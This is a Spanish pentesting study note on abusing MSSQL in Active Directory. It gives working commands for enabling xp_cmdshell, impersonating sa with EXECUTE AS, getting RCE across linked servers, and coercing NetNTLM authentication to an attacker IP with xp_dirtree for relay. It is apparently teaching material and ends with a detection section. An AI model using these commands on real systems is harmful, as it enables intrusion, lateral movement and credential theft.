---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "MSSQL como vía en AD: auth integrada, EXECUTE AS, xp_cmdshell, enlaces de servidor encadenados y la coerción por UNC path injection"
Fecha de actualización: 2026-12-11
Nota previa: "[[52 - Detección y OPSEC de GPO]]"
Nota siguiente: "[[54 - SCCM y MECM en Active Directory]]"
Area: "[[AD MSSQL y SCCM.base|MSSQL y SCCM]]"
---

Los servidores **MSSQL** son omnipresentes en AD y, por cómo se integran con el dominio, una vía recurrente de ejecución y movimiento lateral. Esta nota mira MSSQL con la lente de AD —autenticación integrada, suplantación, enlaces entre servidores y coerción—; los fundamentos del motor y la inyección SQL web viven en [[Bases de Datos.base|Ingeniería/Bases de Datos]] y en el área de SQLi.

> [!tip]+ La invocación real
> La invocación de `PowerUpSQL` y los dos nombres distintos con que el cheat sheet oficial llama al crawler de enlaces: [[67b - Arsenal AD - las invocaciones que importan]].

# Autenticación integrada y enumeración

MSSQL acepta **autenticación de Windows**: un usuario de dominio puede conectarse con su identidad, y las cuentas de servicio de SQL suelen tener privilegios de dominio. Enumeras instancias desde el propio AD (tienen un SPN `MSSQLSvc/...`):

```shell-session
$ nxc mssql 172.16.5.0/23 -u forend -p Klmcargo2 --local-auth   # o -k para Kerberos
$ impacket-mssqlclient inlanefreight.local/forend:Klmcargo2@172.16.5.25 -windows-auth
```

```powershell
# PowerUpSQL (Windows): descubre instancias por SPN y prueba acceso
Get-SQLInstanceDomain | Get-SQLConnectionTest
Get-SQLServerInfo -Instance SQL01
```

<mark style="background: #FFB86CA6;">Que una cuenta de servicio SQL sea `sysadmin` es lo normal, no la excepción</mark> — por eso un kerberoasting de la cuenta de servicio ([[28 - Kerberoasting]]) o un spray que caiga en ella suele dar `sysadmin`.

# De sysadmin a RCE: xp_cmdshell

Si eres `sysadmin`, `xp_cmdshell` ejecuta comandos **como la cuenta de servicio de SQL**:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Lo que ejecutas ahí pasa por `cmd.exe`, con sus reglas propias y no las de `bash`: los operadores, los sustitutos del espacio y la telemetría que deja (Sysmon EID 1 con `sqlservr.exe` como padre) están en [[12 - Command injection en Windows]].

<mark style="background: #FF5582A6;">Si la cuenta de servicio tiene `SeImpersonatePrivilege`</mark> (lo habitual), un ataque *Potato* escala de ahí a `SYSTEM` (ver [[05 - SeImpersonate y la familia Potato]]).

# Suplantación: EXECUTE AS

Aunque no seas sysadmin, puede que tengas permiso `IMPERSONATE` sobre un login que sí lo es. `EXECUTE AS LOGIN` te convierte en él:

```sql
-- ¿A quién puedo suplantar?
SELECT * FROM sys.server_permissions WHERE permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER;   -- ahora eres sa
```

# Enlaces de servidor encadenados (linked servers)

<mark style="background: #ADCCFFA6;">Un *linked server* permite a un MSSQL consultar a otro con credenciales almacenadas</mark>. Si el enlace corre con privilegios altos en el destino, saltas de un servidor a otro —y a veces de un dominio a otro— encadenando `OPENQUERY`:

```sql
-- Enumera enlaces y qué identidad usan
SELECT srvname, isremote FROM master..sysservers;
EXEC ('SELECT SYSTEM_USER') AT [SQL02];
-- RCE en el servidor remoto si el enlace es sysadmin y rpc out está activo
EXEC ('sp_configure ''xp_cmdshell'',1; RECONFIGURE; EXEC xp_cmdshell ''whoami''') AT [SQL02];
```

`PowerUpSQL` automatiza el **crawling** de la cadena de enlaces, que puede tener varios saltos:

```powershell
Get-SQLServerLinkCrawl -Instance SQL01 -Query "SELECT SYSTEM_USER"
```

<mark style="background: #8000E1A6;">Una cadena de enlaces mal configurada es una autopista de movimiento lateral</mark> que BloodHound no ve — hay que enumerarla desde SQL.

# Coerción por UNC path injection

Varias funciones de MSSQL aceptan una ruta UNC y hacen que **la cuenta de servicio de SQL se autentique** contra ella. Apúntala a tu host y captura/relaya el `NetNTLM`:

```sql
EXEC master..xp_dirtree '\\10.10.14.5\share', 1, 1;
EXEC master..xp_fileexist '\\10.10.14.5\share\x';
```

<mark style="background: #FF5582A6;">Con `Responder`/`ntlmrelayx` a la escucha</mark>, obtienes la autenticación de la cuenta de servicio SQL — para crackear o, mejor, **relayar** (a SMB, a LDAP para RBCD, a ADCS). Es un *quick win* incluso sin ser sysadmin: basta con poder ejecutar ese procedimiento.

> [!warning]+ Detección y OPSEC
> Activar `xp_cmdshell` es un evento de alta fidelidad (deshabilitado por defecto desde SQL 2005); el `EXECUTE AS` y el crawling de enlaces quedan en la auditoría de SQL si está activa; la coerción por UNC deja una autenticación de la cuenta de servicio hacia un host inesperado. Detalle en [[55 - Detección y OPSEC de MSSQL y SCCM]].
>
> Fuentes: [PowerUpSQL wiki](https://github.com/NetSPI/PowerUpSQL/wiki), [impacket mssqlclient](https://github.com/fortra/impacket), [HackTricks — MSSQL AD](https://hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server.html). Relay en [[21 - Envenenamiento LLMNR y NBT-NS]]; fundamentos del motor en [[Bases de Datos.base|Bases de Datos]].
